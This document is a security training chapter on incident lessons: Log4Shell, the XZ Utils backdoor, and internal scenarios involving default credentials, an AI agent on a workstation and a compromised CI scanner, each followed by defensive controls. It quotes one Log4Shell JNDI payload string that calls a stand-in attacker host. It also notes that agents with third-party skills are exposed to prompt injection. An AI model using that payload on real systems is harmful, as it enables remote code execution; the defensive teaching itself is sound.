# Security incident lessons

## Why it matters
Incidents show which controls fail in practice. The sources give two kinds: well-known open-source supply-chain cases (Log4Shell, XZ Utils) and internal incident scenarios (default credentials, an AI agent on a workstation, a compromised security scanner in CI). Each ends with a concrete control.

## Core ideas
- **Supply chain attack**: compromising something you depend on (library, build tool, CI action, maintainer account) instead of attacking you directly.
- **Transitive dependency**: a dependency of your dependency; often invisible without an SBOM.
- **Reproducible build**: a build that independently produces bit-identical output from the same source, so tampering in the build step becomes detectable.
- **Cool-off (release delay) period**: deliberately waiting before adopting a new third-party release.
- **Assume breach**: if code or credentials were exposed to a malicious process, treat them as compromised and rotate.

## How it works

### Case 1: Log4Shell (CVE-2021-44228)
Remote code execution in the Apache Log4j Java logging library, disclosed 9 December 2021, CVSS 10.0 (per source). A crafted string such as `${jndi:ldap://attacker.example/x}` in any logged value (for example a request header) made Log4j perform a JNDI lookup to an attacker-controlled server and load a remote class.

![Log4j JNDI attack flow and where to break it](assets/log4shell-jndi-attack-flow.png)

The diagram (from the Swiss GovCERT) shows five steps: the attacker sends a request with a JNDI string in a logged header; the string reaches the vulnerable Log4j; Log4j interpolates it and queries a malicious LDAP server; the LDAP server replies with a reference to a remote Java class; the server deserialises or downloads it and runs the attacker's code. Mitigations are marked per step: block with a WAF, patch or disable Log4j, disable JNDI lookups, disable remote codebases.

Response (source): vendors patched, agencies issued advisories, monitoring was enhanced, workarounds such as disabling JNDI lookups were used where patching was not possible.

Lessons (source): keep libraries current; automate security testing in the build (SCA found affected components and the transitive library that pulled them in; DAST tested running apps); reduce security technical debt. Abandoning popular libraries is not the answer.

### Case 2: XZ Utils backdoor (CVE-2024-3094)
A backdoor in `liblzma` versions 5.6.0 and 5.6.1 enabling unauthorised access via SSH authentication on affected systems, CVSS 10 (per source). Discovered by Andres Freund after noticing unusual SSH login slowness.

![XZ Utils supply chain attack flow](assets/xz-utils-backdoor-supply-chain-flow.png)

The diagram shows: a threat actor creates a fake maintainer-style account and builds reputation through several accounts; it joins the project as a contributor; it publishes malicious release artifacts (v5.6.0, v5.6.1); a victim installs the tarball, whose build scripts (m4 macro, bash scripts) extract an archive and deploy a malicious liblzma object (the diagram's label is misspelled "libzlma.o"); the SSH process, which loads liblzma on affected setups, then gives the attacker remote code execution.

Lessons (source): trust in collaborative projects can be abused; the backdoor was inserted through the release build process rather than visible plain source. > **Note (source conflict):** the source says it "was not present in the open-source code but introduced in the compiled binary". More precisely it was hidden in the release tarballs (obfuscated build scripts and test data) and not in the visible git source tree; this is why comparing release artifacts with source and using reproducible builds matter. Controls: strict access control and MFA for maintainers, monitoring account activity, verifying checksums and signatures, reproducible builds, code audits of critical projects.

### Case 3: Default credentials on a "test" system (internal scenario)
A test system was deployed with the product's default administrative credentials still enabled. An attacker logged in, reached a command line and used the host as a foothold (the host was also turned into a cryptocurrency miner). Because it may have had access to internal resources, the organisation had to assume wider exposure until logs, command history, connections and credentials were reviewed.
Controls: no default credentials in any environment; treat test systems as in scope for security baselines; network isolation; credential inventory and rotation; monitoring.

### Case 4: AI agent installed on a corporate workstation (internal scenario)
A user installed an autonomous AI agent tool on a work laptop and added community-shared "skills" to run penetration tests on code. This is handled as if an unknown user gained access: the agent can reach email, files and shares, skills may contain unknown vulnerabilities, poor prompting or prompt injection, and the data could be wiped or stolen for extortion.
Controls: only approved tools on managed endpoints; least-privilege and sandboxed execution for agents; vet third-party skills like any dependency.

### Case 5: Compromised security scanner in CI (internal scenario)
A nightly pipeline downloaded the latest release of a container scanner and ran it in a temporary Kubernetes workload. The scanner's supply chain was compromised and malicious release artifacts and related GitHub Actions were published for windows of roughly 3 to 12 hours depending on component (per source; not independently verified here). The malicious code could exfiltrate API keys, cloud credentials, CI secrets and service account tokens available to the job. Any credential reachable by the workload had to be treated as exposed.
Controls (source): a release cool-off period; pin known-good versions; verify signatures and checksums; use immutable image digests; limit the runtime secrets available to scan jobs.

```yaml
# Pin by immutable digest, not by a moving tag
container: ghcr.io/example/scanner@sha256:<digest>   # placeholder digest
# Pin third-party actions to a full commit SHA
- uses: example/scan-action@<full-commit-sha>
```

## Example
Responding to "a critical CVE was announced in a popular library": use the SBOM or SCA inventory to find every product and version that includes it (directly or transitively); decide applicability and reachability; apply the vendor fix or a documented workaround; rotate any credential the vulnerable service could read; monitor for exploitation indicators; communicate using the process in [vulnerability disclosure](08-vulnerability-disclosure.md).

## Pitfalls and misconceptions
- "It is only a test system." Test systems with network reach and credentials are attack footholds.
- Automatically consuming "latest" of security tools creates supply-chain exposure; the payload needs to run only once.
- Deleting a leaked secret from the repo is not remediation; rotate it.
- Believing prominent maintainers or signatures guarantee safety; XZ shows long-term social engineering of maintainers.
- Treating AI-assisted attack tooling as hypothetical. The source's training deck says AI speeds up reconnaissance and attack-surface prioritisation for attackers, and recommends: delay adoption of new third-party releases, avoid unvetted downloads and search-engine-promoted tools, maintain key hygiene with a fast rotation plan, and respond to security inquiries promptly. Statistics in that deck (for example a bug-bounty submission increase) are per source and not verified.

## Interview questions
1. **What made Log4Shell so widespread?** Log4j is embedded in countless Java applications, often as a transitive dependency, and attacker-controlled strings reached log statements everywhere.
2. **How do you find out if you are affected by a new library CVE?** SBOM/SCA inventory including transitive dependencies, then reachability analysis.
3. **How was the XZ backdoor found and what does it teach?** A developer noticed odd SSH performance; it shows risks of maintainer social engineering and why reproducible builds and artifact verification matter.
4. **How do you protect CI pipelines from compromised tools?** Pin by digest/commit, verify signatures, delay new releases, minimise secrets and permissions in jobs, and isolate runners.
5. **After a CI compromise, what do you do with secrets?** Treat all reachable credentials as exposed and rotate them.

## Recap
- Supply-chain attacks target what you trust and automatically update.
- You need an inventory (SBOM) before an incident to respond fast.
- Pin dependencies, verify integrity, delay adoption of fresh releases.
- Minimise secrets available to build and scan jobs; rotate after exposure.
- Default credentials and "test" systems are repeat offenders.
- Treat autonomous AI tooling on endpoints as untrusted until approved.

## Sources
- `OSS Guidelines and Use.docx` (section "Case Studies (CVE-2021-44228 & CVE-2024-3094)"; images `image1.png`, `image2.png`)
- `Security Spotlight_Security Incidents  Secure Code Training.pdf` pp.3-9 (internal incident ticket ids and vendor/product references omitted; training-platform slides pp.10-15 are promotional and not used)
- Cross-links: [Open-source governance](09-open-source-governance-and-licensing.md), [Secure SDLC](06-secure-sdlc.md)
